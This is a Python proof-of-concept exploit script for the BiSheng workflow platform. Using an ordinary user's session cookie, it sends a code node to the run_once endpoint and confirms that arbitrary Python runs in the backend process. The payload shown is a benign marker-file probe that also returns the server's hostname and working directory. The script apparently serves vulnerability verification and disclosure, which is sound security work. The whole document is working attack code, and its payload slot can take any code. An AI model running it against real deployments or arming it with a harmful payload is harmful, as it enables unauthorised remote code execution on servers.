#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# PoC — BiSheng v2.6.0-fix2 run_once CodeNode executes arbitrary Python (CWE-94, CVSS 8.8)
# Dynamically verified 2026-11-19 against BiSheng v2.6.0-fix2.

import json
import os
import secrets
import sys
import urllib.error
import urllib.request

BASE = os.environ.get("BISHENG_BASE", "http://127.0.0.1:7860").rstrip("/")
COOKIE = os.environ.get("BISHENG_COOKIE", "")
TAG = secrets.token_hex(6)
MARKER = "BISHENG_MARKER_" + TAG
FLOW_NAME = "bisheng-marker-" + TAG

def request(method, path, body=None, cookie=None, timeout=60):
    data = None if body is None else json.dumps(body).encode("utf-8")
    req = urllib.request.Request(BASE + path, data=data, method=method)
    req.add_header("Content-Type", "application/json")
    if cookie:
        req.add_header("Cookie", cookie)
    try:
        with urllib.request.urlopen(req, timeout=timeout) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as exc:
        return exc.code, exc.read().decode("utf-8", "replace")
    except urllib.error.URLError as exc:
        return -1, repr(exc)

def parse(raw):
    try:
        return json.loads(raw)
    except Exception:
        return {}

def create_flow():
    status, raw = request("POST", "/api/v1/workflow/create", {"name": FLOW_NAME}, COOKIE)
    body = parse(raw)
    flow_id = (body.get("data") or {}).get("id")
    print("[*] create flow: HTTP %s flow_id=%s" % (status, flow_id))
    return flow_id

def start_node():
    return {
        "data": {
            "id": "probe_start",
            "type": "start",
            "name": "probe_start",
            "v": 1,
            "group_params": [{
                "params": [
                    {"key": "guide_word", "value": ""},
                    {"key": "guide_question", "value": ""},
                    {"key": "preset_question", "value": []},
                ]
            }],
        }
    }

def code_node():
    code = (
        "import os\n"
        "import socket\n"
        "import tempfile\n"
        "def main():\n"
        "    path = os.path.join(tempfile.gettempdir(), 'bisheng_marker_' + " + repr(TAG) + ")\n"
        "    with open(path, 'w') as handle:\n"
        "        handle.write(" + repr(MARKER) + ")\n"
        "    with open(path) as handle:\n"
        "        value = handle.read()\n"
        "    os.remove(path)\n"
        "    return {'out': value, 'host': socket.gethostname(), 'cwd': os.getcwd()}\n"
    )
    return {
        "data": {
            "id": "probe_code",
            "type": "code",
            "name": "probe_code",
            "v": 1,
            "group_params": [{
                "params": [
                    {"key": "code", "value": code},
                    {"key": "code_input", "value": []},
                    {"key": "code_output", "value": [
                        {"key": "out"}, {"key": "host"}, {"key": "cwd"}
                    ]},
                ]
            }],
        }
    }

def find_code_output(node):
    found = []
    def walk(value):
        if isinstance(value, dict):
            if value.get("key") == "code_output":
                found.append(value.get("value"))
            for item in value.values():
                walk(item)
        elif isinstance(value, list):
            for item in value:
                walk(item)
    walk(node)
    return found

def run_once(flow_id, node_data, cookie):
    body = {"workflow_id": flow_id, "node_input": {}, "node_data": node_data}
    return request("POST", "/api/v1/workflow/run_once", body, cookie)

if not COOKIE:
    print("[!] BISHENG_COOKIE is not set; set it to an ordinary user's session cookie value.")
    sys.exit(2)

# Case A: the endpoint requires authentication.
status, raw = run_once("0" * 32, code_node(), None)
print("[*] A no session: HTTP %s" % status)

# Case B: the attacker creates a workflow they own.
flow_id = create_flow()
if not flow_id:
    print("[!] flow creation failed; aborting")
    sys.exit(1)

# Case C: a start node runs but executes no supplied code.
status, raw = run_once(flow_id, start_node(), COOKIE)
body = parse(raw)
print("[*] C start node: HTTP %s business status_code %s"
      % (status, body.get("status_code")))

# Case D: a request-supplied code node executes in the backend process.
status, raw = run_once(flow_id, code_node(), COOKIE)
body = parse(raw)
outputs = find_code_output(body.get("data"))
print("[*] D code node: HTTP %s business status_code %s"
      % (status, body.get("status_code")))
print("    code_output: %s" % outputs)
executed = any(isinstance(value, dict) and value.get("out") == MARKER
               for value in outputs)
print("[*] marker echoed by the server: %s" % executed)

# Cleanup: delete the workflow the script created. This is best-effort and
# must not affect the verification result.
cleanup_status, raw = request("DELETE", "/api/v1/flows/" + flow_id, None, COOKIE)
print("[*] cleanup delete flow: HTTP %s" % cleanup_status)
if cleanup_status != 200:
    print("[!] warning: cleanup delete failed; remove the flow manually if needed")
print("[*] the payload removed its own marker file inside the server process")

if not executed:
    sys.exit(1)
